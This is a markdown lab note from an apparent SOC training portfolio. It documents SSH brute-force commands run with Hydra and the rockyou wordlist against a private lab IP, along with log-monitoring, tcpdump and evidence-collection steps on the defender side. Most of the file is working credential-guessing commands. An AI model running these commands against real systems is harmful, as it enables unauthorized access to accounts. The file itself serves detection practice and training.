
# Brute Force Attack Commands (SSH - Hydra)

## 1. Purpose

This file documents the exact commands used to simulate an SSH brute-force attack in the SOC lab.

It is important for:

- reproducibility
- documentation
- portfolio transparency
- interview demonstration

---

## 2. Primary Attack Command

```bash
hydra -l root -P /usr/share/wordlists/rockyou.txt ssh://192.168.117.129
```


## 3. Command Breakdown
Parameter	Description
hydra	attack tool
-l root	target username
-P rockyou.txt	password wordlist
ssh://	protocol
192.168.117.129	target IP (Ubuntu server)
## 4. Safer Lab Version (Recommended)

Limit speed to avoid crashing your lab:

```bash
hydra -l root -P /usr/share/wordlists/rockyou.txt -t 4 ssh://192.168.117.129
```

Option	Meaning
-t 4	limits parallel connections
## 5. Verbose Mode (For Demo / Recording)
```bash
hydra -l root -P /usr/share/wordlists/rockyou.txt -V ssh://192.168.117.129
```
Option	Meaning

-V	show each attempt

Use this when recording GIFs or demos

## 6. Targeting Different User
```bash
hydra -l ubuntu -P /usr/share/wordlists/rockyou.txt ssh://192.168.117.129
```

## 7. Using Username List
```bash
hydra -L users.txt -P /usr/share/wordlists/rockyou.txt ssh://192.168.117.129
```

## 8. Stop After Success
```bash
hydra -l root -P rockyou.txt -f ssh://192.168.117.129
```
Option	Meaning

-f	stop after first valid credential

## 9. Logging Output

Save results for evidence:
```bash
hydra -l root -P rockyou.txt ssh://192.168.117.129 -o hydra-output.txt
```

## 10. Verification Commands (Target Side)

Run on Ubuntu server:

Check failed logins
```bash
sudo grep "Failed password" /var/log/auth.log
```
Monitor live logs
```bash
sudo tail -f /var/log/auth.log
```
## 11. Network Observation (Optional)

From monitoring systems:
```bash
sudo tcpdump -i any port 22
```
## 12. Performance Impact Check

On Ubuntu:
```bash
top
```

or

```bash
htop
```

## 13. Stopping the Attack

Press:

```bash
CTRL + C
```
## 14. Lab Safety Notes

run only inside isolated lab network
avoid high thread counts (-t)
monitor system performance
never run against real systems

## 15. Evidence Collection

After running the attack, capture:

Hydra terminal output
auth.log entries
Wazuh alerts
Security Onion traffic
Prometheus metrics

## 16. Interview Talking Point

If asked:

“What tools did you use for attack simulation?”

Answer:

I used Hydra to simulate SSH brute-force attacks. I controlled the intensity using thread limits and captured logs, network traffic, and system metrics to validate detections across multiple tools.

## 17. Key Takeaway

The command itself is simple.
The value comes from how you observe, detect, and analyze its impact.